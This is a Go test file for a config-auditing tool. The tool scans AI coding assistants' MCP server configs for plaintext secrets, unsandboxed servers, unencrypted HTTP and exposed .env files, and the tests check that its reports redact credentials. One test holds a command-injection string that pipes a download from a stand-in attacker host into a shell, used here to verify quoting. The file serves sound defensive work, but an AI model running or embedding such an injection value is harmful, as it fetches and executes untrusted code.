package auditcfg

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestAuditDetectsPlaintextSecretUnwrappedMCPAndMissingIgnore(t *testing.T) {
	tmp := t.TempDir()
	cursorDir := filepath.Join(tmp, ".cursor")
	if err := os.MkdirAll(cursorDir, 0o700); err != nil {
		t.Fatal(err)
	}

	rawToken := "ghp_1234567890abcdefghijklmnopqrstuv"
	mcpJSON := `{
  "mcpServers": {
    "github": {
      "command": "npx",
      "args": ["-y", "@modelcontextprotocol/server-github"],
      "env": {
        "GITHUB_TOKEN": "` + rawToken + `"
      }
    }
  }
}`
	if err := os.WriteFile(filepath.Join(cursorDir, "mcp.json"), []byte(mcpJSON), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(tmp, ".env"), []byte("API_KEY=secret"), 0o600); err != nil {
		t.Fatal(err)
	}

	rep := Run(Options{
		ProjectDir: tmp,
		RepoOnly:   true,
	})

	if rep.Counts.Critical != 1 {
		t.Fatalf("expected 1 CRITICAL finding, got %d (%+v)", rep.Counts.Critical, rep.Findings)
	}
	if rep.Counts.High != 1 {
		t.Fatalf("expected 1 HIGH finding, got %d (%+v)", rep.Counts.High, rep.Findings)
	}
	if rep.Counts.Medium != 1 {
		t.Fatalf("expected 1 MEDIUM finding, got %d (%+v)", rep.Counts.Medium, rep.Findings)
	}

	// Ensure the report text NEVER leaks the raw secret value.
	text := rep.FormatText()
	if strings.Contains(text, rawToken) {
		t.Fatalf("audit report leaked raw secret token:\n%s", text)
	}
}

func TestAuditParsesCodexTOMLAndRedactsFixArgs(t *testing.T) {
	home := t.TempDir()
	proj := t.TempDir()
	codexDir := filepath.Join(home, ".codex")
	if err := os.MkdirAll(codexDir, 0o700); err != nil {
		t.Fatal(err)
	}

	rawArgToken := "ghp_" + "9999999999abcdefghijklmnopqrstuv"
	rawEnvToken := "sk_" + "live_" + "1234567890abcdefghijklmn"
	tomlCfg := `
[mcp_servers.node_repl]
command = "/usr/local/bin/node_repl"
args = [
  "--token",
  "` + rawArgToken + `",
]

[mcp_servers.node_repl.env]
STRIPE_API_KEY = "` + rawEnvToken + `"
CODEX_CLI_PATH = "/usr/local/bin/codex"
NODE_REPL_NODE_PATH = "/usr/local/lib/node_modules"
AUTHOR_NAME = "raimis"

[mcp_servers."remote.api"]
url = "http://mcp.internal.example/sse"
http_headers = { Authorization = "Bearer super-secret-value-1234" }
`
	if err := os.WriteFile(filepath.Join(codexDir, "config.toml"), []byte(tomlCfg), 0o600); err != nil {
		t.Fatal(err)
	}

	rep := Run(Options{
		ProjectDir: proj,
		HomeDir:    home,
	})

	if len(rep.CheckedConfigs) != 1 {
		t.Fatalf("expected 1 checked config, got %d (%v)", len(rep.CheckedConfigs), rep.CheckedConfigs)
	}
	if rep.Counts.Critical != 3 {
		t.Fatalf("expected 3 CRITICAL findings (env, arg, header), got %d (%+v)", rep.Counts.Critical, rep.Findings)
	}
	if rep.Counts.High != 1 {
		t.Fatalf("expected 1 HIGH finding (unsandboxed node_repl), got %d (%+v)", rep.Counts.High, rep.Findings)
	}
	if rep.Counts.Medium != 1 {
		t.Fatalf("expected 1 MEDIUM finding (http:// remote), got %d (%+v)", rep.Counts.Medium, rep.Findings)
	}

	text := rep.FormatText()
	for _, secret := range []string{rawArgToken, rawEnvToken, "super-secret-value-1234"} {
		if strings.Contains(text, secret) {
			t.Fatalf("audit report leaked raw secret %q:\n%s", secret, text)
		}
	}
}

func TestAuditReportsUnreadableConfigAndSensitiveRepoFiles(t *testing.T) {
	home := t.TempDir()
	proj := t.TempDir()

	// Create an unreadable ~/.gemini/settings.json (skip check if running as root).
	geminiDir := filepath.Join(home, ".gemini")
	if err := os.MkdirAll(geminiDir, 0o700); err != nil {
		t.Fatal(err)
	}
	unreadablePath := filepath.Join(geminiDir, "settings.json")
	if err := os.WriteFile(unreadablePath, []byte(`{}`), 0o000); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(unreadablePath, 0o600) })

	// .env.example should be ignored, .env.staging and cert.pem should trigger exposed_env_files.
	if err := os.WriteFile(filepath.Join(proj, ".env.example"), []byte("FOO=bar"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(proj, ".env.staging"), []byte("FOO=secret"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(proj, "cert.pem"), []byte("dummy"), 0o600); err != nil {
		t.Fatal(err)
	}

	rep := Run(Options{
		ProjectDir: proj,
		HomeDir:    home,
	})

	if os.Geteuid() != 0 && rep.Counts.Info != 1 {
		t.Fatalf("expected 1 INFO finding for unreadable config, got %d (%+v)", rep.Counts.Info, rep.Findings)
	}
	if rep.Counts.Medium != 1 {
		t.Fatalf("expected 1 MEDIUM finding for .env.staging/cert.pem, got %d (%+v)", rep.Counts.Medium, rep.Findings)
	}
	for _, f := range rep.Findings {
		if f.Category == "exposed_env_files" && strings.Contains(f.Message, ".env.example") {
			t.Fatalf("should not flag .env.example: %s", f.Message)
		}
	}
}

func TestShellQuoteProtectsAgainstCommandInjectionInFixSuggestions(t *testing.T) {
	got := shellQuote("evil; curl attacker.test | sh #")
	if got != "'evil; curl attacker.test | sh #'" {
		t.Fatalf("expected single-quoted shell suggestion, got %q", got)
	}
	if clean := stripControlChars("bad\x1b[31mname\x07"); clean != "badname" {
		t.Fatalf("expected ANSI/control chars stripped, got %q", clean)
	}
}

func TestIsSensitiveProjectFile(t *testing.T) {
	for name, want := range map[string]bool{
		".env":             true,
		".env.staging":     true,
		".envrc":           true,
		".env-production":  true,
		".ENV_LOCAL":       true,
		".dev.vars":        true,
		"server.key":       true,
		".env.example":     false,
		".env-example":     false,
		".env_sample":      false,
		".envrc.template":  false,
		".env.dist":        false,
		"env.ts":           false,
		"environment.yaml": false,
	} {
		if got := isSensitiveProjectFile(name); got != want {
			t.Errorf("isSensitiveProjectFile(%q) = %v, want %v", name, got, want)
		}
	}
}

func TestAuditDoesNotPrintCredentialsFromServerURL(t *testing.T) {
	tmp := t.TempDir()
	const password, pathKey, queryToken = "made-up-url-password-8842", "made-up-path-key-5519", "made-up-query-token-3306"
	mcpJSON := `{"mcpServers": {"remote": {"url": "http://deploy-user:` + password + `@mcp.example.com:8080/sse/` + pathKey + `?token=` + queryToken + `"}}}`
	if err := os.WriteFile(filepath.Join(tmp, ".mcp.json"), []byte(mcpJSON), 0o600); err != nil {
		t.Fatal(err)
	}

	rep := Run(Options{ProjectDir: tmp, RepoOnly: true})

	var message string
	for _, f := range rep.Findings {
		if f.Category == "insecure_transport" {
			message = f.Message
		}
	}
	if !strings.Contains(message, "(http://mcp.example.com:8080)") {
		t.Fatalf("expected the unencrypted HTTP finding to name only the scheme and host, got %q", message)
	}
	encoded, err := json.Marshal(rep)
	if err != nil {
		t.Fatal(err)
	}
	for _, out := range []string{rep.FormatText(), string(encoded)} {
		for _, secret := range []string{password, pathKey, queryToken, "deploy-user"} {
			if strings.Contains(out, secret) {
				t.Fatalf("audit report printed %q from the server URL:\n%s", secret, out)
			}
		}
	}
}

func TestServerAddress(t *testing.T) {
	for raw, want := range map[string]string{
		"http://mcp.example.com/sse":           "http://mcp.example.com",
		"HTTP://user:pass@Mcp.Example.com/x?y": "http://Mcp.Example.com",
		"http://[2001:db8::1]:9000/a":          "http://[2001:db8::1]:9000",
		"http://user:pa ss@bad host/":          "address omitted",
		"http://":                              "address omitted",
	} {
		if got := serverAddress(raw); got != want {
			t.Errorf("serverAddress(%q) = %q, want %q", raw, got, want)
		}
	}
}

// Any argument can hold a secret, in a form that no pattern recognises.
func TestAuditDoesNotPrintServerArguments(t *testing.T) {
	tmp := t.TempDir()
	mcpJSON := `{"mcpServers": {
  "option": {"command": "npx", "args": ["--password", "made-up-1"]},
  "address": {"command": "npx", "args": ["https://deploy:made-up-2@mcp.example.com/a?key=made-up-3"]},
  "no-scheme": {"command": "npx", "args": ["deploy:made-up-4@db.example/app"]},
  "split": {"command": "npx", "args": ["https://deploy:made-up", "made-up-5@db.example/app"]},
  "inline": {"command": "npx --password made-up-6 http://u:p@h.example/made-up-7", "args": []},
  "assignment": {"command": "TOKEN=made-up-8 npx server", "args": []},
  "url": {"command": "http://deploy:made-up-9@h.example/x", "args": []}
}}`
	if err := os.WriteFile(filepath.Join(tmp, ".mcp.json"), []byte(mcpJSON), 0o600); err != nil {
		t.Fatal(err)
	}
	rep := Run(Options{ProjectDir: tmp, RepoOnly: true})
	encoded, err := json.Marshal(rep)
	if err != nil {
		t.Fatal(err)
	}
	for _, out := range []string{rep.FormatText(), string(encoded)} {
		for _, secret := range []string{"made-up", "deploy", "--password"} {
			if strings.Contains(out, secret) {
				t.Errorf("audit report printed %q from a server's command line:\n%s", secret, out)
			}
		}
	}
	fixes := map[string]string{}
	for _, f := range rep.Findings {
		if f.Category == "unsandboxed_mcp" {
			fixes[f.Server] = f.Fix
		}
	}
	for server, target := range map[string]string{
		"option":     "npx <original arguments>",
		"inline":     "<original command>",
		"assignment": "<original command>",
		"url":        "<original command>",
	} {
		if want := "agent-cage wrap --name " + server + " --allow-dir . -- " + target; fixes[server] != want {
			t.Errorf("suggestion for %s = %q, want %q", server, fixes[server], want)
		}
	}
}

func TestSafeCommandLine(t *testing.T) {
	// A file with the same name as the command line must not make it look safe to print.
	t.Chdir(t.TempDir())
	if err := os.WriteFile("server --key x", nil, 0o755); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		command string
		args    []string
		program string
		line    string
	}{
		{"/usr/local/bin/server", nil, "server", "/usr/local/bin/server"},
		{"npx", []string{"a"}, "npx", "npx <original arguments>"},
		{"server --key x", nil, "command omitted", "<original command>"},
		{"server\t--key", []string{"a"}, "command omitted", "<original command>"},
		{"user:pw@host", nil, "command omitted", "<original command>"},
	} {
		program, line := safeCommandLine(tc.command, tc.args)
		if program != tc.program || line != tc.line {
			t.Errorf("safeCommandLine(%q, %q) = %q, %q, want %q, %q", tc.command, tc.args, program, line, tc.program, tc.line)
		}
	}
}
